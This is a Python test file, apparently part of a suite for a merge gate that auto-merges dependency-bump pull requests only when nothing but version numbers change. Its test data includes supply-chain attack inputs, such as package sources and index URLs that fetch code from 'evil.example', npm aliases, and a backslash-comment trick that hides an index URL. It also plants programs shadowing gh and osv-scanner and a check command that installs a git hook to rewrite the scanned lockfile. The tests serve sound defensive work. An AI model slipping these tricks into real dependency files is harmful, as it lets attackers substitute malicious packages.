    def test_a_package_that_appears_in_a_lockfile_of_another_ecosystem_is_new(self) -> None:
        self.make(base=(("package-lock.json", "six", "1.0.0", ()), ("requirements.txt", "keep", "1.0.0", ())),
                  head=(("package-lock.json", "six", "1.0.0", ()), ("requirements.txt", "keep", "1.0.1", ()),
                        ("requirements.txt", "six", "9.0.0", ())))
        self.assertEqual(self.run_gate().returncode, 0)

    def test_a_package_without_a_version_is_refused(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.16", ()), ("package-lock.json", "mystery", "", ())))
        self.assertRefused(self.run_gate(), "mystery")

    def test_a_scan_with_only_broken_accepted_findings_is_a_successful_scan(self) -> None:
        # exit 3 of the scan script: no Findings, a broken [[IgnoredVulns]] entry; the gate reads the packages as usual
        broken = '[[IgnoredVulns]]\nid = "CVE-2020-0001"\n'
        self.make(base_files={"osv-scanner.toml": broken}, head_files={"osv-scanner.toml": broken})
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.merge_calls(), [])

    def test_a_scan_with_only_broken_accepted_findings_still_has_its_versions_compared(self) -> None:
        broken = '[[IgnoredVulns]]\nid = "CVE-2020-0001"\n'
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ()),), head=(("package-lock.json", "lodash", "5.0.0", ()),),
                  base_files={"osv-scanner.toml": broken}, head_files={"osv-scanner.toml": broken})
        self.assertRefused(self.run_gate(), "lodash")

    def test_a_scan_that_cannot_run_is_could_not_run(self) -> None:
        self.make(head_files={STUB_FILE: stub_lock('{"results": "broken"}')})
        self.assertCouldNotRun(self.run_gate(), "not scanned")

    # --- tools missing -----------------------------------------------------------------------------------------------

    def test_gh_missing_could_not_run(self) -> None:
        self.make()
        self.assertCouldNotRun(self.run_gate(gh=False), "gh")

    def test_gh_not_authenticated_could_not_run(self) -> None:
        self.make(auth=False)
        self.assertCouldNotRun(self.run_gate(), "authenticated")

    def test_a_repository_that_is_not_on_github_could_not_run(self) -> None:
        self.make(not_github=True)
        self.assertCouldNotRun(self.run_gate(), "GitHub")

    def test_osv_scanner_missing_could_not_run(self) -> None:
        self.make()
        self.assertCouldNotRun(self.run_gate(osv=False), "osv-scanner")

    # --- programs planted in the pull request -----------------------------------------------------------------------

    def planted(self, *names: str) -> dict[str, str]:
        """Files that would record themselves in <temp>/planted.txt when run (put in the base commit, so they sit in the
        checkout without being part of the pull request's diff)."""
        marker = self.base / "planted.txt"
        return {name: (f'@echo %~f0>> "{marker}"\r\n@exit /b 1\r\n' if name.endswith(".bat")
                       else f'#!/bin/sh\necho "$0" >> "{marker.as_posix()}"\nexit 1\n') for name in names}

    def test_a_program_planted_in_the_pull_request_is_never_run_in_place_of_gh_or_osv_scanner(self) -> None:
        # Windows searches the current directory before PATH; an entry for the checkout or `.` must not count either
        for name in ("current directory only", "checkout and . on PATH", "checkout subfolder on PATH",
                     "started in a subfolder that is on PATH"):
            with self.subTest(name=name):
                self.fresh()
                stubs_first = path_without("osv-scanner", "gh", first=self.base / "stubs-on-path")
                path = {"current directory only": None,
                        "checkout and . on PATH": os.pathsep.join([str(self.repo), ".", stubs_first]),
                        "checkout subfolder on PATH": os.pathsep.join([str(self.repo / "bin"), stubs_first]),
                        "started in a subfolder that is on PATH": os.pathsep.join([str(self.repo / "bin"), stubs_first])}[name]
                files = {}
                for folder in ("", "bin/"):
                    for file, body in self.planted("gh.bat", "gh", "osv-scanner.bat", "osv-scanner", "git.bat", "git").items():
                        files[folder + file] = body
                self.make(base_files=files)
                r = self.run_gate(path=path, cwd=self.repo / "bin" if name.startswith("started") else None)
                marker = self.base / "planted.txt"
                self.assertFalse(marker.exists(), f"code from the pull request ran: {marker.read_text() if marker.exists() else ''}")
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                self.assertEqual(self.merge_calls(), [])

    # --- the shell of the check command ------------------------------------------------------------------------------

    @unittest.skipUnless(os.name == "nt", "the cmd fallback only exists on Windows")
    def test_the_check_command_runs_through_cmd_when_git_has_no_bash(self) -> None:
        # GIT_EXEC_PATH makes `git --exec-path` name a folder with no bash beside it; git's own builtins still work
        nowhere = str(self.base / "nowhere" / "libexec" / "git-core")
        # `if exist` is a syntax error for bash, so a pass proves cmd ran it
        self.make(base_claude="Check everything: `if exist stub\\package-lock.json (exit /b 0) else (exit /b 1)`\n")
        r = self.run_gate(GIT_EXEC_PATH=nowhere)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.fresh()
        self.make(base_claude="Check everything: `if exist no-such-file (exit /b 0) else (exit /b 1)`\n")
        self.assertRefused(self.run_gate(GIT_EXEC_PATH=nowhere), "check command failed")

    # --- Q11: the gate reports, judges before it runs anything of the pull request, and says every reason -------------

    def test_every_reason_is_printed_not_only_the_first(self) -> None:
        self.make(base=(("package-lock.json", "left", "1.0.0", ()),), head=(("package-lock.json", "left", "2.0.0", ()),),
                  files=("src/app.py",), base_claude=CLAUDE + OPT_OUT + "\n")
        r = self.run_gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        for reason in ("no auto-merge", "src/app.py", "major"):
            self.assertIn(reason, r.stdout)
        self.assertEqual(self.merge_calls(), [])

    def marked_check(self, marker: Path) -> str:
        return f"# P\n\nCheck everything: `echo ran > {marker.as_posix()}`\n"

    def test_the_check_command_runs_after_the_judgement_and_only_for_a_pull_request_nothing_else_refused(self) -> None:
        marker = self.base / "check-ran.txt"
        self.make(base_claude=self.marked_check(marker))
        self.assertMergeable(self.run_gate())
        self.assertTrue(marker.exists(), "a mergeable pull request has passed the check command")
        marker.unlink()
        self.fresh()
        self.make(base_claude=self.marked_check(marker), base=(("package-lock.json", "left", "1.0.0", ()),),
                  head=(("package-lock.json", "left", "2.0.0", ()),))
        self.assertRefused(self.run_gate(), "major")
        self.assertFalse(marker.exists(), "no code of a refused pull request runs")

    def test_a_check_command_that_plants_a_git_hook_cannot_change_what_the_scans_read(self) -> None:
        # pass 7, V1: the check command ran before the scans and left a post-checkout hook that rewrote the scanned
        # tree to the base lockfile; a major step then merged
        plant = ("git show origin/main:stub/package-lock.json > stub/package-lock.json")
        claude = (f"# P\n\nCheck everything: `printf '#!/bin/sh\\n{plant}\\n' > .git/hooks/post-checkout "
                  "&& chmod +x .git/hooks/post-checkout`\n")
        self.make(base_claude=claude, head=(("package-lock.json", "lodash", "5.0.0", ()),))
        self.assertRefused(self.run_gate(), "major")

    def test_a_hook_that_is_already_in_the_repository_does_not_run_when_the_scan_trees_are_made(self) -> None:
        self.make()
        marker = self.base / "hook-ran.txt"
        hook = self.repo / ".git" / "hooks" / "post-checkout"
        hook.write_text(f"#!/bin/sh\necho ran > {marker.as_posix()}\n", encoding="utf-8", newline="\n")
        hook.chmod(0o755)
        self.assertMergeable(self.run_gate())
        self.assertFalse(marker.exists(), "git hooks are off while the scan trees are checked out")

    # --- Q11e: a changed manifest comes with its lockfile --------------------------------------------------------------

    NPM_MANIFEST = '{"name": "a", "dependencies": {"left": "%s"}}\n'
    NPM_LOCK = ('{"lockfileVersion": 3, "packages": {"": {"name": "a", "dependencies": {"left": "%s"}}, "node_modules/left": '
                '{"version": "%s", "resolved": "https://registry.npmjs.org/left/-/left-%s.tgz", "integrity": "sha512-%s"}}}\n')

    def npm_files(self, version: str) -> dict[str, str]:
        return {"package.json": self.NPM_MANIFEST % ("^" + version),
                "package-lock.json": self.NPM_LOCK % ("^" + version, version, version, version)}

    def test_a_manifest_that_changes_without_the_lockfile_beside_it_refuses(self) -> None:
        # pass 7, V3: `^1.0.0` to `^9.0.0` in package.json alone; the scans of the unchanged lockfile see no step
        self.make(base_files=self.npm_files("1.0.0"), head_files={"package.json": self.NPM_MANIFEST % "^9.0.0"})
        self.assertRefused(self.run_gate(), "package-lock.json, which governs it")

    def test_a_manifest_that_changes_together_with_its_lockfile_is_judged_by_the_other_rules(self) -> None:
        self.make(base_files=self.npm_files("1.0.0"), head_files=self.npm_files("1.0.1"))
        self.assertMergeable(self.run_gate())

    def test_a_pyproject_that_changes_without_its_uv_lock_refuses(self) -> None:
        toml = '[project]\nname = "a"\nversion = "0"\ndependencies = ["left>=%s"]\n'
        self.make(base_files={"pyproject.toml": toml % "1.0", "uv.lock": "version = 1\n"}, head_files={"pyproject.toml": toml % "9.0"})
        self.assertRefused(self.run_gate(), "uv.lock, which governs it")

    def test_a_requirements_file_has_no_lockfile_to_move_with(self) -> None:
        self.make(base_files={"requirements.txt": "left==1.0.0\n"}, head_files={"requirements.txt": "left==1.0.1\n"})
        self.assertMergeable(self.run_gate())

    def test_a_wait_of_zero_seconds_is_a_wait_the_gate_can_keep(self) -> None:
        # pass 7, V7: a mutant that rejected 0 survived
        self.make()
        self.assertMergeable(self.run_gate(wait="0", poll="0"))

    # --- housekeeping ------------------------------------------------------------------------------------------------

    def worktrees(self) -> list[str]:
        return [line for line in git(self.repo, "worktree", "list", "--porcelain").splitlines() if line.startswith("worktree ")]

    def test_the_scan_worktrees_are_removed_after_a_merge_and_after_a_refusal(self) -> None:
        self.make()
        self.assertEqual(self.run_gate().returncode, 0)
        self.assertEqual(len(self.worktrees()), 1, self.worktrees())
        self.fresh()
        self.make(base=(("package-lock.json", "left", "1.0.0", ()),), head=(("package-lock.json", "left", "2.0.0", ()),))
        self.assertRefused(self.run_gate(), "major")
        self.assertEqual(len(self.worktrees()), 1, self.worktrees())

    # --- Q9c: the scans read the committed trees, and the check command cannot change what is judged -----------------------

    REWRITES = "git checkout HEAD~1 -- stub/package-lock.json"  # what an `npm install` or a formatter in a check command can do

    def test_a_check_command_that_rewrites_the_lockfile_does_not_hide_a_major_step(self) -> None:
        # pass 6, F4 (p6c): the head commit holds lodash 5.0.0; the check command put the base lockfile back before the scan
        self.make(base_claude=f"# P\n\nCheck everything: `{self.REWRITES}`\n", head=(("package-lock.json", "lodash", "5.0.0", ()),))
        self.assertRefused(self.run_gate(), "major")  # judged before the check command, which then never runs

    def test_the_head_scan_reads_the_committed_tree_even_when_git_is_told_not_to_see_the_change(self) -> None:
        hide = "git show HEAD~1:stub/package-lock.json > stub/package-lock.json && git update-index --assume-unchanged stub/package-lock.json"
        self.make(base_claude=f"# P\n\nCheck everything: `{hide}`\n", head=(("package-lock.json", "lodash", "5.0.0", ()),))
        r = self.run_gate()
        self.assertEqual(git(self.repo, "status", "--porcelain", "--untracked-files=no"), "", "the working tree must look clean here")
        self.assertRefused(r, "major")

    def test_a_check_command_that_rewrites_a_tracked_file_after_the_judgement_adds_a_reason(self) -> None:
        self.make(base_claude=f"# P\n\nCheck everything: `{self.REWRITES}`\n")
        self.assertRefused(self.run_gate(), "the check command")

    def test_a_check_command_that_moves_head_refuses(self) -> None:
        self.make(base_claude="# P\n\nCheck everything: `git -c user.name=t -c user.email=t@example.com commit -q --allow-empty -m moved`\n")
        self.assertRefused(self.run_gate(), "the check command")
        self.fresh()
        self.make(base_claude="# P\n\nCheck everything: `git checkout -q --detach HEAD~1`\n")
        self.assertRefused(self.run_gate(), "the check command")

    def test_a_check_command_that_leaves_an_untracked_file_does_not_refuse(self) -> None:
        self.make(base_claude="# P\n\nCheck everything: `echo built > build-output.txt`\n")
        self.assertEqual(self.run_gate().returncode, 0)

    # --- the environment and the tools' own output ---------------------------------------------------------------------

    def test_a_wait_or_poll_that_is_not_a_finite_non_negative_number_could_not_run(self) -> None:
        for name, argument in (("VULN_MERGE_WAIT_S", "wait"), ("VULN_MERGE_POLL_S", "poll")):
            for value in ("nan", "inf", "-inf", "-1", "abc", ""):
                with self.subTest(name=name, value=value):
                    self.fresh()
                    self.make()
                    self.assertCouldNotRun(self.run_gate(**{argument: value}), name)

    def test_gh_output_of_the_wrong_type_could_not_run_and_is_no_traceback(self) -> None:
        self.make()
        self.cfg["repo"]["defaultBranchRef"] = "main"
        r = self.run_gate()
        self.assertCouldNotRun(r, "could not run")
        self.assertNotIn("Traceback", r.stderr)

    def test_main_turns_any_unexpected_error_into_could_not_run(self) -> None:
        err = io.TextIOWrapper(io.BytesIO(), encoding="utf-8")
        with unittest.mock.patch.object(merge_gate, "gate", side_effect=TypeError("boom")), \
                unittest.mock.patch("sys.stderr", err), unittest.mock.patch("sys.stdout", io.TextIOWrapper(io.BytesIO(), encoding="utf-8")):
            self.assertEqual(merge_gate.main(["merge_gate.py", "7"]), 2)
        err.seek(0)
        shown = err.read()
        self.assertIn("could not run", shown)
        self.assertIn("boom", shown)

    def test_the_scan_scripts_stored_result_is_unchanged_after_the_gate_runs(self) -> None:
        self.make()
        env = dict(os.environ, PATH=os.pathsep.join([str(self.base / "pre"), os.environ["PATH"]]), PYTHONUTF8="1",
                   VULN_SCAN_KEV_SOURCE=str(self.base / "no-kev.json"), VULN_SCAN_KEV_CACHE=str(self.base / "kev.json"))
        pre = self.base / "pre"
        pre.mkdir()
        for name in ("osv-scanner.bat", "osv-scanner", "stub_osv.py"):
            if (self.stubs / name).exists():
                (pre / name).write_bytes((self.stubs / name).read_bytes())
                (pre / name).chmod(0o755)
        first = subprocess.run([sys.executable, str(SCAN)], cwd=self.repo, env=env, capture_output=True, text=True)
        self.assertEqual(first.returncode, 0, first.stdout + first.stderr)
        state = Path(git(self.repo, "rev-parse", "--path-format=absolute", "--git-common-dir"))
        before = {p.name: p.read_bytes() for p in state.glob("vuln-scan*")}
        self.assertTrue(before, "the scan script should have stored a result")
        self.assertEqual(self.run_gate().returncode, 0)
        self.assertEqual({p.name: p.read_bytes() for p in state.glob("vuln-scan*")}, before)


class ContentCase(unittest.TestCase):
    """`merge_gate.content_problems` at function level: a process per case would cost minutes."""

    @staticmethod
    def problems(name: str, before: str | None, after: str | None) -> str:
        return "\n".join(merge_gate.content_problems(name, before, after))

    def refuses(self, name: str, before: str | None, after: str | None, fragment: str) -> None:
        shown = self.problems(name, before, after)
        self.assertNotEqual(shown, "", f"{name}: expected a refusal")
        self.assertIn(fragment, shown, f"{name}: expected a refusal naming {fragment!r}, got {shown!r}")

    def accepts(self, name: str, before: str | None, after: str | None) -> None:
        self.assertEqual(self.problems(name, before, after), "", f"{name} should be accepted")


class ContentRulesTest(ContentCase):
    """Default deny at function level (`merge_gate.content_problems`): a changed file of an allowlisted kind may only
    change versions of packages from the same source. One table per kind of file, because a process per case would cost
    minutes (the end-to-end cases are in GateTest). Each refusal row is a way to make a dependency come from somewhere
    else."""

    # --- manifests: entries of the dependency sections ---------------------------------------------------------------

    def test_npm_entries_must_be_registry_version_specifiers(self) -> None:
        base = '{"dependencies": {"left": "1.0.0"}}'
        for spec in ("git+https://evil.example/x.git", "file:./src/evil", "link:../x", "npm:evil@1.0.1",
                     "https://evil.example/left.tgz", "github:user/repo", "user/repo", "git://evil.example/x", "$left",
                     "workspace:*", "../local", "latest", "next", "left-1.0.1.tgz", "1.0.1.tgz"):
            with self.subTest(spec=spec):
                self.refuses("package.json", base, json.dumps({"dependencies": {"left": spec}}), "dependencies.left")
        for section, entry in (("devDependencies", "file:x"), ("optionalDependencies", "link:x"),
                               ("peerDependencies", "git+ssh://x"), ("resolutions", "npm:evil@1"),
                               ("overrides", "npm:evil@1.0.0")):
            with self.subTest(section=section):
                self.refuses("package.json", "{}", json.dumps({section: {"left": entry}}), f"{section}.left")
        self.refuses("package.json", "{}", '{"overrides": {"a": {"b": "file:x"}}}', "overrides.a")
        self.refuses("package.json", "{}", '{"pnpm": {"overrides": {"a": "link:x"}}}', "pnpm.overrides.a")
        self.refuses("package.json", "{}", '{"bundleDependencies": {"a": 1}}', "bundleDependencies")
        self.refuses("package.json", "{}", '{"dependencies": "left"}', "dependencies")
        for spec in ("1.0.1", "^1.2.3", "~1.2", ">=1.2.3 <2", "1.x", "*", "1.0.0 - 2.0.0", "^1 || ^2", "v1.0.1", "1.0.0-beta.1"):
            with self.subTest(spec=spec):
                self.accepts("package.json", base, json.dumps({"dependencies": {"left": spec}}))

    def test_a_source_that_was_already_in_the_base_is_left_alone_while_another_entry_changes(self) -> None:
        before = json.dumps({"dependencies": {"left": "1.0.0", "fork": "git+https://x.example/f.git"}})
        self.accepts("package.json", before, before.replace("1.0.0", "1.0.1"))
        self.refuses("package.json", before, before.replace("x.example", "y.example"), "dependencies.fork")

    def test_pyproject_entries_must_be_registry_requirements(self) -> None:
        base = '[project]\nname = "app"\ndependencies = ["left==1.0.0"]\n'
        for req in ("left @ https://evil.example/left.whl", "left @ file:///src/evil", "left @ git+https://x/y",
                    "git+https://x/y", "-e .", "left==1.0 ; python_version < '3.9' @ x"):
            with self.subTest(req=req):
                self.refuses("pyproject.toml", base, base.replace("left==1.0.0", req), "project.dependencies")
        self.refuses("pyproject.toml", base, base + '[build-system]\nrequires = ["x @ https://e.example/x.whl"]\n',
                     "build-system.requires")
        self.refuses("pyproject.toml", base, base + '[tool.uv]\noverride-dependencies = ["x @ https://e/x"]\n',
                     "tool.uv.override-dependencies")
        self.refuses("pyproject.toml", base, base + '[project.optional-dependencies]\ndev = ["x @ https://e/x"]\n',
                     "project.optional-dependencies.dev")
        self.refuses("pyproject.toml", base, base + '[dependency-groups]\ndev = ["x @ https://e/x"]\n', "dependency-groups.dev")
        for req in ("left==1.0.1", "left>=1.0,<2", "left (>=1.0)", "left ==1.0.1"):
            with self.subTest(req=req):
                self.accepts("pyproject.toml", base, base.replace("left==1.0.0", req))
        for before, after in (("left[extra]~=1.0", "left[extra]~=1.1"), ("left==1.0 ; python_version < '3.9'", "left==1.1 ; python_version < '3.9'"),
                              ("Left_Pkg.x===1.0+local", "Left_Pkg.x===1.0+other")):
            with self.subTest(req=before):
                self.accepts("pyproject.toml", base.replace("left==1.0.0", before), base.replace("left==1.0.0", after))
                self.refuses("pyproject.toml", base, base.replace("left==1.0.0", after), "project.dependencies")  # not a plain pin

    def test_requirements_lines_must_be_registry_pins(self) -> None:
        base = "left==1.0.0\n"
        for line in ("--extra-index-url https://evil.example/simple", "--index-url https://evil.example/simple",
                     "-i https://evil.example", "-e .", "-e git+https://evil.example/x.git#egg=x", "-r other.txt",
                     "--find-links https://evil.example", "left @ https://evil.example/left.whl",
                     "git+https://evil.example/x.git", "./local/pkg", "left==1.0.0 --global-option=x",
                     "https://evil.example/left.whl", "--trusted-host evil.example"):
            with self.subTest(line=line):
                self.refuses("requirements.txt", base, base + line + "\n", line.split()[0])
        for text in ("left==1.0.1\n", "left>=1.0,<2\n", "left ==1.0.1\n\n"):
            with self.subTest(text=text):
                self.accepts("requirements-dev.txt", base, text)
        for before, after in (("# comment\nleft==1.0.0  # pinned\n\n", "# comment\nleft==1.0.1  # pinned\n"),
                              ("left==1.0.0 \\\n    --hash=sha256:aa \\\n    --hash=sha256:bb\n",
                               "left==1.0.1 \\\n    --hash=sha256:cc \\\n    --hash=sha256:dd\n"),
                              ("Left_x[extra]==1.0.0 ; python_version < '3.9'\n", "Left_x[extra]==1.0.1 ; python_version < '3.9'\n"),
                              ("left==1.0.0\nright==2.0.0\n", "left==1.0.1\nright==2.1.0\n")):
            with self.subTest(after=after):
                self.accepts("requirements-dev.txt", before, after)
        for text in ("# comment\nleft==1.0.1  # pinned\n", "left==1.0.1\nright==2.0.0\n", "Left_x[extra]==1.0.1\n"):
            with self.subTest(refused=text):
                self.refuses("requirements-dev.txt", base, text, "more than version numbers")
        keeps = "--index-url https://corp.example/simple\nleft==1.0.0\n"
        self.accepts("requirements.txt", keeps, keeps.replace("1.0.0", "1.0.1"))
        self.refuses("requirements.txt", keeps, keeps.replace("corp", "evil"), "--index-url")

    # --- lockfiles: an entry keeps its source, an integrity value changes only with its version ----------------------------

    # --- kinds of file --------------------------------------------------------------------------------------------

    def test_an_added_file_refuses_for_every_kind_that_can_merge(self) -> None:
        for name, text in (("package.json", "{}"), ("pyproject.toml", ""), ("requirements.txt", "a==1\n"),
                           ("package-lock.json", "{}"), ("uv.lock", "version = 1\n")):
            with self.subTest(name=name):
                self.refuses(name, None, text, "the pull request adds")

    def test_a_deleted_file_is_compared_with_an_empty_one_so_its_packages_are_removed(self) -> None:
        self.refuses("package.json", '{"dependencies": {"a": "1"}}', None, "dependencies.a")
        self.refuses("requirements.txt", "a==1\n", None, "removed")
        self.accepts("package.json", "{}", None)
        self.accepts("requirements.txt", "# only a comment\n", "# only a comment\n")

    def test_a_file_that_does_not_parse_refuses(self) -> None:
        for name, bad in (("package-lock.json", "{nope"), ("uv.lock", "[[package]]\n"), ("uv.lock", "= 1"),
                          ("package-lock.json", "[1]"), ("pyproject.toml", "[project\n")):
            with self.subTest(name=name):
                self.refuses(name, "", bad, "cannot be read")

    # --- sentinels of the comparison (mutants that survived pass 3) --------------------------------------------------

    def test_a_key_that_is_null_on_one_side_and_missing_on_the_other_is_a_difference(self) -> None:
        parse = merge_gate.parse_manifest
        self.assertEqual(merge_gate.differing_keys(parse("package.json", '{"a": null}'), parse("package.json", "{}")), ["a"])
        self.assertEqual(merge_gate.differing_keys(parse("package.json", "{}"), parse("package.json", '{"a": null}')), ["a"])

    def test_a_table_that_disappears_is_a_difference_whether_it_is_empty_or_holds_declarations(self) -> None:
        parse = merge_gate.parse_manifest
        self.assertEqual(merge_gate.differing_keys(parse("pyproject.toml", "[tool.poetry]\n"), parse("pyproject.toml", "")),
                         ["tool.poetry"])
        self.assertEqual(merge_gate.differing_keys(parse("pyproject.toml", "[tool.poetry.dependencies]\nx = '1'\n"),
                                                   parse("pyproject.toml", "")), ["tool.poetry.dependencies.x"])


class VersionsOnlyTest(ContentCase):
    """Owner decision Q5 (2026-12-21): only version numbers may differ from the base. With every version specifier masked,
    a changed manifest equals its base; a lockfile entry's download URL with its version masked equals the base entry's,
    an entry new to the lockfile uses only its ecosystem's canonical registry URL, and a hash changes only with its
    version. One bump, then one refusal each for a rename, an added and a removed package and a change of extras,
    markers or features, per kind of manifest."""

    NO = "more than version numbers"

    def check_kind(self, name: str, base: str, bump: str, refusals: dict[str, str]) -> None:
        with self.subTest(name=name, case="a pure version bump"):
            self.accepts(name, base, bump)
        for label, after in refusals.items():
            with self.subTest(name=name, case=label):
                self.refuses(name, base, after, self.NO)

    # --- manifests ---------------------------------------------------------------------------------------------------

    def test_package_json(self) -> None:
        base = ('{"dependencies": {"left": "1.0.0"}, "peerDependenciesMeta": {"left": {"optional": true}}, '
                '"bundleDependencies": ["left"], "overrides": {"a": {"b": "1.0.0"}}}')
        self.check_kind("package.json", base, base.replace("1.0.0", "^1.0.1"), {
            "rename": base.replace('"left": "1.0.0"', '"right": "1.0.0"'),
            "add": base.replace('{"left": "1.0.0"}', '{"left": "1.0.0", "right": "1.0.0"}'),
            "remove": base.replace('{"left": "1.0.0"}', "{}"),
            "dist-tag": base.replace('"left": "1.0.0"', '"left": "latest"'),
            "alias": base.replace('"left": "1.0.0"', '"left": "npm:evil@1.0.0"'),
            "optional flag": base.replace("true", "false"),
            "bundled name": base.replace('["left"]', '["evil"]'),
            "nested override renamed": base.replace('"b": "1.0.0"', '"c": "1.0.0"')})

    PYPROJECT = ('[project]\nname = "app"\ndependencies = ["left[a]==1.0.0 ; python_version < \'3.9\'", "other>=1.0"]\n'
                 '[project.optional-dependencies]\ndev = ["tool==1.0.0"]\n'
                 '[dependency-groups]\ndev = ["tool==1.0.0", {include-group = "lint"}]\nlint = ["ruff==1.0.0"]\n'
                 '[build-system]\nrequires = ["setuptools>=61"]\n')

    def test_pyproject_toml(self) -> None:
        base = self.PYPROJECT
        self.check_kind("pyproject.toml", base, base.replace("1.0.0", "1.0.1").replace(">=61", ">=62"), {
            "rename": base.replace('"left[a]', '"right[a]'), "add": base.replace('"other>=1.0"', '"other>=1.0", "third>=1"'),
            "remove": base.replace(', "other>=1.0"', ""), "extras": base.replace("left[a]", "left[b]"),
            "marker": base.replace("< '3.9'", "< '3.10'"),
            "include-group": base.replace('include-group = "lint"', 'include-group = "evil"'),
            "build requirement renamed": base.replace("setuptools", "evil")})

    REQUIREMENTS = ("left[a]==1.0.0 ; python_version < '3.9' \\\n    --hash=sha256:aa \\\n    --hash=sha256:bb\n"
                    "# via app\nright==2.0.0\n")

    def test_requirements_txt(self) -> None:
        base = self.REQUIREMENTS
        bumped = base.replace("left[a]==1.0.0", "left[a]==1.0.1").replace("sha256:bb", "sha256:cc \\\n    --hash=sha256:dd")
        self.check_kind("requirements.txt", base, bumped, {
            "rename": base.replace("right==", "other=="), "add": base + "third==1.0.0\n", "remove": base.replace("right==2.0.0\n", ""),
            "extras": base.replace("[a]", "[b]"), "marker": base.replace("'3.9'", "'3.10'"),
            "comment": base.replace("# via app", "# via evil"), "comment added": base + "# note\n",
            "inline option": base.replace("right==2.0.0", "right==2.0.0 --global-option=x"),
            "order": "right==2.0.0\n# via app\n" + base.split("# via app\n")[0].replace("right==2.0.0\n", "")})

    def test_an_option_on_a_requirement_line_is_named_as_the_reason(self) -> None:
        # kills mutant req_inline_opt_ok: without the inline-option branch the refusal would name another reason
        self.refuses("requirements.txt", "left==1.0.0\n", "left==1.0.0 --global-option=x\n", "an option on a requirement line")
        self.refuses("requirements.txt", "left==1.0.0\n", "left==1.0.0 -e x\n", "an option on a requirement line")

    def test_a_hash_changes_only_with_its_version(self) -> None:
        # Q5d: the same version with other or fewer hashes is another file under the same name
        base = self.REQUIREMENTS
        self.refuses("requirements.txt", base, base.replace("sha256:bb", "sha256:cc"), "hashes change without a version change")
        self.refuses("requirements.txt", base, base.replace(" \\\n    --hash=sha256:bb", ""),
                     "hashes change without a version change")
        self.refuses("requirements.txt", "left==1.0.0 --hash=sha256:aa\n", "left==1.0.0 --hash=sha256:bb\n",
                     "hashes change without a version change")
        self.accepts("requirements.txt", "left==1.0.0 --hash=sha256:aa\n", "left==1.0.1 --hash=sha256:bb\n")

    # --- F5: a file is not a version ----------------------------------------------------------------------------------

    def test_a_file_name_is_not_a_version(self) -> None:
        self.refuses("package.json", '{"dependencies": {"left": "1.0.0"}}', '{"dependencies": {"left": "left-1.0.1.tgz"}}', self.NO)
        self.refuses("package.json", '{"dependencies": {"left": "1.0.0"}}', '{"dependencies": {"left": "1.0.1.tgz"}}', self.NO)
        for text in ("left-1.0.1.tar.gz\n", "left==1.0.1.tar.gz\n", "left.whl\n"):
            with self.subTest(text=text):
                self.refuses("requirements.txt", "left==1.0.0\n", text, self.NO)
                self.refuses("pyproject.toml", '[project]\ndependencies = ["left==1.0.0"]\n',
                             f'[project]\ndependencies = ["{text.strip()}"]\n', self.NO)

    # --- F1: pip does not join a comment to the next line --------------------------------------------------------------

    def test_a_comment_ending_in_a_backslash_does_not_hide_the_next_line(self) -> None:
        base = "left==1.0.0\n"
        self.refuses("requirements.txt", base, "left==1.0.1\n# note \\\n--index-url https://evil.example/simple\n", "--index-url")
        self.refuses("requirements.txt", base, "left==1.0.1\n   # note \\\n-e git+https://evil.example/x.git#egg=x\n", "-e git")
        self.refuses("requirements.txt", base, "left==1.0.1\n# a \\\n# b \\\n--extra-index-url https://evil.example\n", "--extra-index-url")

    def test_a_backslash_followed_by_a_space_does_not_continue_the_line_for_pip(self) -> None:
        self.assertEqual(merge_gate.requirement_lines("a==1 \\ \n--index-url u\n"), ["a==1 \\", "--index-url u"])
        self.assertEqual(merge_gate.requirement_lines("a==1 \\\n--hash=sha256:aa\n"), ["a==1 --hash=sha256:aa"])
        self.assertEqual(merge_gate.requirement_lines("# c \\\nb==1\n"), ["b==1"])

    # --- lockfiles: Q5b, Q5c, Q5d -------------------------------------------------------------------------------------


class PassFiveTest(ContentCase):
    """The findings of adversarial pass 5 (2026-12-21) and owner decision Q8: a lockfile's project entry and every entry
    whose version did not change equal the base except version numbers, dependency lists included."""

    NO = "more than version numbers"

    # --- V3: a version in package.json is what npm-package-arg types as a version or a range -------------------------

    def test_an_npm_spec_that_npm_reads_as_a_dist_tag_is_not_a_version(self) -> None:
        base = '{"dependencies": {"left": "1.0.0"}}'
        for spec in ("1abc", "1.2.3.4", "v1x", "1.0.0_beta", "1!2", "x.y.z", "*.evil", "1e3", "1.0.0.tbz", "1.2.x.y", "1..2",
                     "", "a1.0.0", "^", ">=", "1.0.0 -", "1.0.0 || ||| 2", "1.0.0 evil"):  # the last four: npm drops the bad part, the gate refuses
            with self.subTest(spec=spec):
                self.refuses("package.json", base, json.dumps({"dependencies": {"left": spec}}), "dependencies.left")
        for section in ("devDependencies", "optionalDependencies", "peerDependencies", "overrides", "resolutions"):
            with self.subTest(section=section):
                self.refuses("package.json", json.dumps({section: {"left": "1.0.0"}}), json.dumps({section: {"left": "1abc"}}),
                             f"{section}.left")

    def test_an_npm_spec_that_npm_reads_as_a_range_is_a_version(self) -> None:
        base = '{"dependencies": {"left": "1.0.0"}}'
        for spec in ("1.0.1", "^1.2.3", "~1.2", "~>1.2.3", ">=1.2.3 <2", ">= 1.2.3", "1.x", "1.X.x", "*", "x", "1.0.0 - 2.0.0",
                     "^1 || ^2", "v1.0.1", "=1.0.1", "1.0.0-beta.1", "1.0.0+build.5", "<1.0.0 || >=2", "1.2.3abc"):
            with self.subTest(spec=spec):
                self.accepts("package.json", base, json.dumps({"dependencies": {"left": spec}}))

    # --- V4: pip's archive extensions --------------------------------------------------------------------------------

    def test_every_archive_extension_pip_knows_is_a_file_not_a_version(self) -> None:
        for ext in (".zip", ".whl", ".tar.bz2", ".tbz", ".tar.xz", ".txz", ".tlz", ".tar.lz", ".tar.lzma", ".tar", ".tar.gz", ".tgz"):
            with self.subTest(ext=ext):
                self.refuses("requirements.txt", "left==1.0.0\n", f"left==1.0.1{ext}\n", self.NO)
                self.refuses("requirements.txt", "left==1.0.0\n", f"left-1.0.1{ext}\n", self.NO)
                self.refuses("pyproject.toml", '[project]\ndependencies = ["left==1.0.0"]\n',
                             f'[project]\ndependencies = ["left==1.0.1{ext}"]\n', self.NO)

    # --- survivors of the mutation run: each states one refusal -----------------------------------------------------

